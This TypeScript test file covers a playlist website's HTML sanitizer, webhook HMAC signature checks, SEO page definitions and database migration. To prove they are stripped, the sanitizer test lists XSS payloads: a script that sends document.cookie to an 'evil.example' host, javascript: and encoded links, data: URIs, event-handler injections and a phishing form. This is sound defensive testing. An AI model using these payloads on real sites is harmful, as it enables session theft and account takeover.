import test from "node:test";
import assert from "node:assert/strict";
import { createHash, createHmac } from "node:crypto";
import { readFile } from "node:fs/promises";
import { PGlite } from "@electric-sql/pglite";
import type { Database } from "../server/db";
import {
  countWords,
  extractLeadImage,
  extractMetaDescription,
  formatEditorialHtml,
  safeJsonLd,
  sanitizeHtml,
  stripLeadingH1,
} from "../lib/sanitize-html";
import {
  getRelatedSeoTools,
  getSeoToolBySlug,
  SEO_TOOLS,
} from "../lib/seo-tools";
import {
  createHarborClient,
  createHarborWebhookHandler,
  getPublishedGuideBySlug,
  listPublishedGuides,
  signHarborPayload,
  slugifyTitle,
  upsertSeoPage,
  verifyHarborSignature,
} from "../server/harbor";

function adapter(pg: PGlite): Database {
  return {
    query: (sql, params) => pg.query(sql, params),
    transaction: (work) =>
      pg.transaction(async (tx) => {
        const db: Database = {
          query: (sql, params) => tx.query(sql, params),
          transaction: (nested) => nested(db),
        };
        return work(db);
      }),
  };
}

async function setupSeoSchema(pg: PGlite) {
  await pg.exec("CREATE SCHEMA playlist_app; SET search_path = playlist_app, public;");
  await pg.exec(await readFile("db/007-seo-pages.sql", "utf8"));
}

test("verifyHarborSignature verifies HMAC-SHA256 keyed by sha256_hex(apiKey)", () => {
  const apiKey = "hb_test_key_never_real_12345";
  const rawBody = JSON.stringify({ id: "job_1", type: "article", status: "completed" });

  // Independently compute expected signature per Harbor specification.
  const secret = createHash("sha256").update(apiKey, "utf8").digest("hex");
  const expectedHex = createHmac("sha256", secret).update(rawBody).digest("hex");
  const header = `sha256=${expectedHex}`;

  assert.equal(signHarborPayload(rawBody, apiKey), header);
  assert.equal(verifyHarborSignature(rawBody, header, apiKey), true);
  assert.equal(verifyHarborSignature(Buffer.from(rawBody, "utf8"), header, apiKey), true);

  // Rejects tampered body, wrong key, bad prefix, malformed hex, or missing values.
  assert.equal(verifyHarborSignature(`${rawBody} `, header, apiKey), false);
  assert.equal(verifyHarborSignature(rawBody, header, "hb_other_key"), false);
  assert.equal(verifyHarborSignature(rawBody, expectedHex, apiKey), false);
  assert.equal(verifyHarborSignature(rawBody, "sha256=deadbeef", apiKey), false);
  assert.equal(verifyHarborSignature(rawBody, "sha256=zzzz", apiKey), false);
  assert.equal(verifyHarborSignature(rawBody, null, apiKey), false);
  assert.equal(verifyHarborSignature(rawBody, header, ""), false);
});

test("sanitizeHtml strips active XSS payloads while preserving safe editorial markup", () => {
  const dirty = `
    <h2>How to Clean a YouTube Playlist</h2>
    <p onclick="alert(1)" onmouseover=alert(2)>Start with <strong>read-only</strong> checks.</p>
    <script>fetch("https://evil.example/steal?c=" + document.cookie)</script>
    <scr<script>ipt>alert("nested")</scr</script>ipt>
    <iframe src="https://evil.example/frame"></iframe>
    <object data="https://evil.example/obj.swf"></object>
    <embed src="https://evil.example/embed.swf" />
    <style>body { display: none; }</style>
    <form action="https://evil.example/phish"><input name="email" /><button>Go</button></form>
    <svg onload="alert('svg')"><script>alert(1)</script></svg>
    <a href="javascript:alert(1)">Bad JS link</a>
    <a href="JaVaScRiPt:alert(2)">Mixed JS link</a>
    <a href="&#x6a;avascript:alert(3)">Entity JS link</a>
    <a href="data:text/html,<script>alert(4)</script>">Data link</a>
    <a href="https://example.org/study" target="_blank">Safe external link</a>
    <a href="https://vidlistpro.com/tools" target="_blank">Internal tool link</a>
    <img src="javascript:alert(5)" onerror="alert(6)" alt="bad" />
    <img src="data:image/svg+xml,<svg onload=alert(7)>" alt="bad-data" />
    <img src="https://vidlistpro.com/preview.png" alt="Preview" onerror="alert(8)" />
    <blockquote><p>Keep your original playlist intact.</p></blockquote>
  `;

  const clean = sanitizeHtml(dirty);

  // Dangerous tags & handlers completely removed.
  assert.doesNotMatch(clean, /<script/i);
  assert.doesNotMatch(clean, /<iframe/i);
  assert.doesNotMatch(clean, /<object/i);
  assert.doesNotMatch(clean, /<embed/i);
  assert.doesNotMatch(clean, /<style/i);
  assert.doesNotMatch(clean, /<form/i);
  assert.doesNotMatch(clean, /<svg/i);
  assert.doesNotMatch(clean, /\son[a-z]+\s*=/i);
  assert.doesNotMatch(clean, /javascript:/i);
  assert.doesNotMatch(clean, /data:/i);
  assert.doesNotMatch(clean, /document\.cookie/i);
  assert.doesNotMatch(clean, /phish/i);

  // Safe markup preserved and external target="_blank" hardened.
  assert.match(clean, /<h2>How to Clean a YouTube Playlist<\/h2>/);
  assert.match(clean, /<strong>read-only<\/strong>/);
  assert.match(
    clean,
    /<a href="https:\/\/example\.org\/study" target="_blank" rel="noopener noreferrer">Safe external link<\/a>/,
  );
  assert.match(
    clean,
    /<a href="https:\/\/vidlistpro\.com\/tools">Internal tool link<\/a>/,
  );
  assert.equal(
    stripLeadingH1("<h1>Duplicate Title</h1>\n<p>Real lead paragraph.</p>"),
    "<p>Real lead paragraph.</p>",
  );
  assert.equal(
    extractMetaDescription("<h1>Duplicate Title</h1>\n<p>Real lead paragraph.</p>"),
    "Real lead paragraph.",
  );
  const formatted = formatEditorialHtml(
    "<h1>Title</h1>\n<div><div><div>Did You Know?</div></div><div>83% speed up lectures.</div><div>Source: Study</div></div>",
  );
  assert.doesNotMatch(formatted, /<h1/i);
  assert.match(
    formatted,
    /<blockquote><p><strong>Did You Know\?<\/strong> 83% speed up lectures\.<\/p><p>Source: Study<\/p><\/blockquote>/,
  );
  assert.match(
    clean,
    /<img src="https:\/\/vidlistpro\.com\/preview\.png" alt="Preview" loading="lazy" \/>/,
  );
  assert.match(clean, /<blockquote><p>Keep your original playlist intact\.<\/p><\/blockquote>/);

  // Helper checks.
  assert.equal(countWords("<p>One two <strong>three</strong></p><script>bad()</script>"), 3);
  assert.equal(extractMetaDescription("<p>Short summary here.</p>", 160), "Short summary here.");
  assert.doesNotMatch(safeJsonLd({ html: "</script><script>alert(1)</script>" }), /<\/script>/i);
  assert.deepEqual(
    extractLeadImage(
      '<p>Lead</p><img src="javascript:alert(1)" alt="bad" /><img src="/images/guides/test.jpg" alt="Guide Cover" />',
    ),
    { src: "/images/guides/test.jpg", alt: "Guide Cover" },
  );
  assert.equal(extractLeadImage("<p>No images here</p>"), null);
});

test("slugifyTitle normalizes punctuation, diacritics, and fallbacks", () => {
  assert.equal(
    slugifyTitle("How to Export a YouTube Playlist to CSV (2026 Guide!)"),
    "how-to-export-a-youtube-playlist-to-csv-2026-guide",
  );
  assert.equal(slugifyTitle("Café & Résumé — Curation"), "cafe-resume-curation");
  assert.equal(slugifyTitle("   !!!   ", "job_42"), "job-42");
});

test("SEO_TOOLS defines 7 unique tool pages with valid cross-links and FAQs", () => {
  const expectedSlugs = [
    "youtube-playlist-length-calculator",
    "find-duplicate-youtube-playlist-videos",
    "find-deleted-youtube-playlist-videos",
    "sort-youtube-playlist-by-duration",
    "export-youtube-playlist-to-csv",
    "search-youtube-playlist-by-keyword",
    "pockettube-alternative-playlist-cleanup",
  ];

  assert.equal(SEO_TOOLS.length, 7);
  assert.deepEqual(
    SEO_TOOLS.map((t) => t.slug),
    expectedSlugs,
  );

  for (const slug of expectedSlugs) {
    const tool = getSeoToolBySlug(slug);
    assert.ok(tool, `missing tool ${slug}`);
    assert.ok(tool.faqs.length >= 3, `expected FAQs for ${slug}`);
    assert.ok(tool.metaDescription.length >= 80, `metaDescription too short for ${slug}`);
    const related = getRelatedSeoTools(slug);
    assert.equal(related.length, 3, `expected 3 related tools for ${slug}`);
    assert.ok(
      related.every((r) => r.slug !== slug),
      `tool ${slug} must not link to itself`,
    );
  }
});

test("seo_page migration enables RLS, revokes PUBLIC access, and supports upsert/read + signed webhook", async () => {
  const pg = new PGlite();
  try {
    await setupSeoSchema(pg);
    const db = adapter(pg);

    // Verify RLS enabled and PUBLIC privileges revoked.
    const rlsRes = await pg.query<{ rowsecurity: boolean }>(
      `SELECT rowsecurity FROM pg_tables WHERE schemaname = 'playlist_app' AND tablename = 'seo_page'`,
    );
    assert.equal(rlsRes.rows[0]?.rowsecurity, true);

    const privRes = await pg.query<{ can_select: boolean; can_insert: boolean }>(
      `SELECT
        has_table_privilege('public', 'playlist_app.seo_page', 'SELECT') AS can_select,
        has_table_privilege('public', 'playlist_app.seo_page', 'INSERT') AS can_insert`,
    );
    assert.equal(privRes.rows[0]?.can_select, false);
    assert.equal(privRes.rows[0]?.can_insert, false);

    // Direct upsert sanitizes XSS and persists cleanly.
    const stored = await upsertSeoPage(
      {
        id: "harbor-job-1",
        kind: "guide",
        title: "Clean Up Large YouTube Playlists",
        htmlContent:
          '<p>Step one.</p><img src="/images/guides/playlist-search-transcript.jpg" alt="Search cover" /><script>alert(\'xss\')</script>',
        publishedAt: "2026-10-01T12:00:00Z",
      },
      db,
    );
    assert.equal(stored.slug, "clean-up-large-youtube-playlists");
    assert.equal(
      stored.htmlContent,
      '<p>Step one.</p><img src="/images/guides/playlist-search-transcript.jpg" alt="Search cover" loading="lazy" />',
    );
    assert.equal(stored.featuredImage, "/images/guides/playlist-search-transcript.jpg");
    assert.equal(stored.featuredImageAlt, "Search cover");
    assert.equal(stored.wordCount, 2);

    // Draft page is excluded from published queries.
    await upsertSeoPage(
      {
        id: "harbor-job-draft",
        kind: "guide",
        title: "Unpublished Draft Guide",
        htmlContent: "<p>Draft body</p>",
        status: "draft",
      },
      db,
    );

    // Slug collision across distinct IDs resolves deterministically without crashing.
    const collision = await upsertSeoPage(
      {
        id: "harbor-job-2",
        kind: "landing_page",
        title: "Clean Up Large YouTube Playlists",
        htmlContent: "<p>Second version</p>",
        publishedAt: "2026-10-02T12:00:00Z",
      },
      db,
    );
    assert.notEqual(collision.slug, stored.slug);
    assert.ok(collision.slug.startsWith("clean-up-large-youtube-playlists-"));

    const publishedList = await listPublishedGuides({}, db);
    assert.equal(publishedList.length, 2);
    assert.equal(publishedList[0].id, "harbor-job-2");
    assert.equal(publishedList[0].featuredImage, null);
    assert.equal(publishedList[1].id, "harbor-job-1");
    assert.equal(publishedList[1].featuredImage, "/images/guides/playlist-search-transcript.jpg");
    assert.equal(publishedList[1].featuredImageAlt, "Search cover");

    const fetched = await getPublishedGuideBySlug(stored.slug, db);
    assert.ok(fetched);
    assert.equal(fetched.id, "harbor-job-1");
    assert.equal(await getPublishedGuideBySlug("unpublished-draft-guide", db), null);

    // Test webhook handler responses (503 unconfigured, 401 bad sig, 200 ignored, 200 stored).
    const unconfiguredHandler = createHarborWebhookHandler({
      getApiKey: () => "",
      getDb: () => db,
    });
    const unconfiguredRes = await unconfiguredHandler(
      new Request("https://vidlistpro.com/api/webhooks/harbor", {
        method: "POST",
        body: "{}",
      }),
    );
    assert.equal(unconfiguredRes.status, 503);

    const apiKey = "hb_webhook_secret_test_key";
    const handler = createHarborWebhookHandler({
      getApiKey: () => apiKey,
      getDb: () => db,
    });

    const badSigRes = await handler(
      new Request("https://vidlistpro.com/api/webhooks/harbor", {
        method: "POST",
        headers: { "x-harbor-signature": "sha256=" + "0".repeat(64) },
        body: JSON.stringify({ id: "j1", type: "article", status: "completed" }),
      }),
    );
    assert.equal(badSigRes.status, 401);

    // Non-terminal job returns 200 ignored.
    const queuedBody = JSON.stringify({
      id: "harbor-queued-1",
      type: "article",
      status: "generating",
      title: "In Progress",
    });
    const queuedRes = await handler(
      new Request("https://vidlistpro.com/api/webhooks/harbor", {
        method: "POST",
        headers: { "x-harbor-signature": signHarborPayload(queuedBody, apiKey) },
        body: queuedBody,
      }),
    );
    assert.equal(queuedRes.status, 200);
    const queuedJson = (await queuedRes.json()) as { action: string };
    assert.equal(queuedJson.action, "ignored");

    // Completed article job with XSS gets verified, sanitized, and stored.
    const completedBody = JSON.stringify({
      id: "harbor-article-99",
      type: "article",
      status: "completed",
      title: "Find Hidden Deleted Videos in Playlists",
      content:
        '<h2>Audit Dead Links</h2><p>Use <a href="javascript:alert(1)">bad</a> or <a href="/tools/find-deleted-youtube-playlist-videos">our tool</a>.</p><iframe src="https://evil.test"></iframe>',
      word_count: 14,
    });
    const completedRes = await handler(
      new Request("https://vidlistpro.com/api/webhooks/harbor", {
        method: "POST",
        headers: { "x-harbor-signature": signHarborPayload(completedBody, apiKey) },
        body: completedBody,
      }),
    );
    assert.equal(completedRes.status, 200);
    const completedJson = (await completedRes.json()) as {
      action: string;
      slug: string;
      kind: string;
    };
    assert.equal(completedJson.action, "stored");
    assert.equal(completedJson.slug, "find-hidden-deleted-videos-in-playlists");
    assert.equal(completedJson.kind, "guide");

    const webhookStored = await getPublishedGuideBySlug(
      "find-hidden-deleted-videos-in-playlists",
      db,
    );
    assert.ok(webhookStored);
    assert.doesNotMatch(webhookStored.htmlContent, /javascript:|<iframe/i);
    assert.match(
      webhookStored.htmlContent,
      /href="\/tools\/find-deleted-youtube-playlist-videos"/,
    );
  } finally {
    await pg.close();
  }
});

test("listPublishedGuides and getPublishedGuideBySlug degrade gracefully without DATABASE_URL", async () => {
  const previousUrl = process.env.DATABASE_URL;
  delete process.env.DATABASE_URL;
  try {
    assert.deepEqual(await listPublishedGuides(), []);
    assert.equal(await getPublishedGuideBySlug("anything"), null);
  } finally {
    if (previousUrl !== undefined) process.env.DATABASE_URL = previousUrl;
  }
});

test("createHarborClient sends Bearer auth header and hits expected v1 endpoints", async () => {
  const calls: Array<{ url: string; method?: string; auth?: string | null; body?: string }> = [];
  const fakeFetch: typeof fetch = async (input, init) => {
    const url = typeof input === "string" ? input : input.toString();
    const headers = new Headers(init?.headers);
    calls.push({
      url,
      method: init?.method,
      auth: headers.get("Authorization"),
      body: typeof init?.body === "string" ? init.body : undefined,
    });
    return new Response(
      JSON.stringify({ items: [{ id: "a1", type: "article", status: "completed" }], has_more: false }),
      { status: 200, headers: { "Content-Type": "application/json" } },
    );
  };

  const client = createHarborClient({
    apiKey: "hb_mock_token",
    baseUrl: "https://outgoing-oyster-428.convex.site/v1/",
    fetchImpl: fakeFetch,
  });

  const list = await client.listArticles({ limit: 25, cursor: "cur_1" });
  assert.equal(list.items.length, 1);
  assert.equal(
    calls[0].url,
    "https://outgoing-oyster-428.convex.site/v1/articles?limit=25&cursor=cur_1",
  );
  assert.equal(calls[0].auth, "Bearer hb_mock_token");
});
